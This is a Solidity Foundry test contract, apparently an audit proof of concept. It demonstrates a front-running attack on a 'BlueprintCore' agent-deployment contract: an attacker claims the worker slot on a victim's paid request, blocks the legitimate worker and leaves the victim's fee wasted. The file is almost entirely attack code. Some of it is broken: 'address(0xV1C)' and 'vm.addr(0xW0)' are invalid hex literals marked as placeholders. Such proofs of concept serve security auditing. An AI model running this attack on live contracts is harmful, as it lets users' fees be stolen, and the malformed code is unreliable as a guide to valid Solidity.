// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L01_r1 is ExhibitHarness {
    address constant VICTIM = address(0xV1C); // placeholder replaced below

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _paidAgentRequest(address user, bytes32 pid) private returns (bytes32 reqId) {
        vm.startPrank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        reqId = blueprint.createAgentWithToken(pid, "base64Proposal", address(0), "app.crestal.network", address(mockToken));
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xB0B);
        address worker = vm.addr(0xW0); // replaced below
        worker = vm.addr(0x1234);
        address attacker = vm.addr(0xA77AC);

        // realistic protocol state: payment token enabled with a real cost
        _setupPayment();
        mockToken.mint(victim, 1000e18);

        // register what to watch before any funds move
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // victim pays fees and creates a public deployment request (worker = dummyAddress)
        bytes32 pidA = bytes32(uint256(111));
        bytes32 reqA = _paidAgentRequest(victim, pidA);

        // BEFORE attack: legitimate worker picks up the paid request (must succeed)
        vm.startPrank(worker);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, reqA))
        );
        vm.stopPrank();
        assertTrue(okBefore, "legit worker pickup failed before attack");

        // victim pays fees again for a second agent (fresh request)
        bytes32 pidB = bytes32(uint256(222));
        bytes32 reqB = _paidAgentRequest(victim, pidB);

        // ATTACK: attacker front-runs the victim's intended worker pickup with a
        // high-priority-fee tx in the same block and claims the worker slot
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // attacker is now the assigned worker and will never deploy anything
        (BlueprintCore.Status st, address assignedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(uint8(st), uint8(BlueprintCore.Status.Pickup), "request not picked up");
        assertEq(assignedWorker, attacker, "attacker did not steal worker slot");

        // AFTER attack: the legitimate worker's fresh pickup of the paid request is blocked
        vm.startPrank(worker);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        vm.stopPrank();
        assertFalse(okAfter, "worker pickup should be blocked by attacker");

        // victim paid 200e18 in fees; the second 100e18 bought a deployment that
        // will never be fulfilled because the attacker holds the worker slot
        assertEq(mockToken.balanceOf(victim), 800e18, "victim fees not taken");
    }
}
